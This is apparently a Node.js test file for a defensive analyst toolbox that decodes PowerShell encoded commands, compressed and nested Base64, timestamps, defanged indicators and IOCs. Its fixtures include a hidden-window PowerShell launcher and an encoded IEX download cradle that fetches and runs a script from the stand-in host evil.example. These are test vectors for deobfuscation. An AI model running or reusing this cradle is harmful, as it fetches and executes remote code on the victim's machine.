// Toolbox decoders: node --test tests/  (Node 18+; vectors made independently with Python's base64/gzip/zlib)
"use strict";
const test = require("node:test");
const assert = require("node:assert/strict");
const TB = require("../app/static/toolbox.js");

const PS_ENC = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAiAGgAdAB0AHAAOgAvAC8AZQB2AGkAbAAuAGUAeABhAG0AcABsAGUALwBhAC4AcABzADEAIgApAA==";
const PS_TEXT = 'IEX (New-Object Net.WebClient).DownloadString("http://evil.example/a.ps1")';
const last = (layers) => layers[layers.length - 1];

test("PowerShell -enc in a full command line, any flag prefix", async () => {
  for (const flag of ["-e", "-en", "-enc", "-EncodedCommand", "-ec", "/enc", "-ENC"]) {
    const l = await TB.peel(`powershell.exe -nop -w hidden ${flag} ${PS_ENC}`, { powershell: true });
    assert.equal(last(l).text, PS_TEXT, flag);
    assert.equal(last(l).encoding, "UTF-16LE");
  }
});

test("-ExecutionPolicy value is not taken as an encoded command", () => {
  assert.deepEqual(TB.psEncodedArgs("powershell -ExecutionPolicy Unrestricted -File a.ps1"), []);
});

test("bare -enc payload decodes in the Base64 tab too", async () => {
  assert.equal(last(await TB.peel(PS_ENC)).text, PS_TEXT);
});

test("FromBase64String + GzipStream is unwrapped", async () => {
  const s = "$s=New-Object IO.MemoryStream(,[Convert]::FromBase64String('H4sIAAAAAAAC/wsvyixJ1fXILy5RKCjPS00BAPVlO/4QAAAA'));IEX (New-Object IO.StreamReader(New-Object IO.Compression.GzipStream($s,[IO.Compression.CompressionMode]::Decompress))).ReadToEnd()";
  const l = await TB.peel(s, { powershell: true });
  assert.equal(last(l).text, "Write-Host pwned");
  assert.ok(l.some((x) => x.step === "gzip decompress"));
});

test("FromBase64String + DeflateStream (raw deflate) is unwrapped", async () => {
  const s = "IEX(New-Object IO.StreamReader((New-Object IO.Compression.DeflateStream([IO.MemoryStream][Convert]::FromBase64String('Cy5JLCrRDSjKT04tLlZITsxJBgA='),[IO.Compression.CompressionMode]::Decompress)),[Text.Encoding]::ASCII)).ReadToEnd()";
  assert.equal(last(await TB.peel(s, { powershell: true })).text, "Start-Process calc");
});

test("nested Base64 is peeled layer by layer", async () => {
  const l = await TB.peel("YUdWc2JHOGdibVZ6ZEdWa0lIZHZjbXhr");
  assert.equal(last(l).text, "hello nested world");
  assert.equal(l.filter((x) => x.step === "Base64 decode").length, 2);
});

test("URL-safe Base64 without padding", () => {
  assert.equal(new TextDecoder().decode(TB.b64decode("aGk_Pz8-")), "hi???>");
});

test("binary result stops with bytes, not garbage text", async () => {
  const l = await TB.peel(TB.b64encode(new Uint8Array([0x4d, 0x5a, 0x90, 0, 3, 0, 0, 0, 4, 0, 0, 0, 0xff, 0xff, 0, 0])));
  assert.ok(last(l).bytes);
});

test("plain words and hex are not taken as Base64", () => {
  assert.equal(TB.looksB64("password"), false);
  assert.equal(TB.looksB64("deadbeefcafebabe"), false);
});

test("timestamps: FILETIME decimal, hex BE, hex LE, WebKit, Unix", () => {
  const has = (v, label, utc) => assert.ok(TB.timestamps(v).some((r) => r.label === label && r.utc.startsWith(utc)), `${v} ${label}`);
  has("133000000000000000", "FILETIME (100 ns since 1601)", "2022-06-18 04:26:40");
  has("0x01D882CB9B208000", "FILETIME (hex)", "2022-06-18 04:26:40");
  has("0080209bcb82d801", "FILETIME (hex, little-endian bytes)", "2022-06-18 04:26:40");
  has("13300000000000000", "WebKit / Chrome (µs since 1601)", "2022-06-18 04:26:40");
  has("1700000000", "Unix seconds", "2023-11-14 22:13:20");
  has("1700000000123", "Unix milliseconds", "2023-11-14 22:13:20");
  has("2026-12-09T20:45:00Z", "Date text", "2026-12-09 20:45:00");
  assert.equal(TB.timestamps("12").length, 0);
});

test("refang and defang", () => {
  assert.equal(TB.refang("hxxps[://]evil[.]example[.]com/a and 10[.]0[.]0[.]1 bob[@]corp[.]com"),
    "https://evil.example.com/a and 10.0.0.1 bob@corp.com");
  assert.equal(TB.defang("see http://evil.example.com/x.php from 8.8.8.8"), "see hxxp[://]evil[.]example[.]com/x.php from 8[.]8[.]8[.]8");
  assert.equal(TB.defang("ran invoice.exe"), "ran invoice.exe");
  assert.equal(TB.refang(TB.defang("https://a.b.example/p?q=1")), "https://a.b.example/p?q=1");
});

test("IOC extraction refangs and de-duplicates", () => {
  const r = TB.iocs("c2 hxxp://bad[.]example/x 1.2.3.4 1.2.3.4 d41d8cd98f00b204e9800998ecf8427e run.exe user@corp.example");
  assert.deepEqual(r.ipv4, ["1.2.3.4"]);
  assert.deepEqual(r.url, ["http://bad.example/x"]);
  assert.deepEqual(r.md5, ["d41d8cd98f00b204e9800998ecf8427e"]);
  assert.ok(r.domain.includes("bad.example") && !r.domain.includes("run.exe") && !r.domain.includes("corp.example"));
  assert.deepEqual(r.email, ["user@corp.example"]);
});

test("URL decode repeats, hex and escapes", () => {
  assert.equal(TB.urlDecodeAll("a%253Cb%253E").text, "a<b>");
  assert.equal(new TextDecoder().decode(TB.hexToBytes("0x48 0x69 \\x21")), "Hi!");
  assert.equal(TB.unescapeText("\\u0041%u0042\\x43"), "ABC");
});

test("guessTab picks a sensible tab", () => {
  assert.equal(TB.guessTab(`powershell -enc ${PS_ENC}`), "powershell");
  assert.equal(TB.guessTab("133000000000000000"), "timestamp");
  assert.equal(TB.guessTab("1998-05-21 17:51:00"), "timestamp");
  assert.equal(TB.guessTab("hxxp://x[.]y"), "defang");
  assert.equal(TB.guessTab("a%20b"), "url");
  assert.equal(TB.guessTab("YUdWc2JHOGdibVZ6ZEdWa0lIZHZjbXhr"), "base64");
});

test("CyberChef link carries recipe and Base64 input in the fragment only", () => {
  const u = TB.cyberchefUrl("a+b=c", "base64");
  assert.ok(u.startsWith("/cyberchef/#recipe=From_Base64("));
  assert.ok(!u.split("#")[1].includes("+"));
  const input = decodeURIComponent(u.split("&input=")[1]);
  assert.equal(new TextDecoder().decode(TB.b64decode(input)), "a+b=c");
});
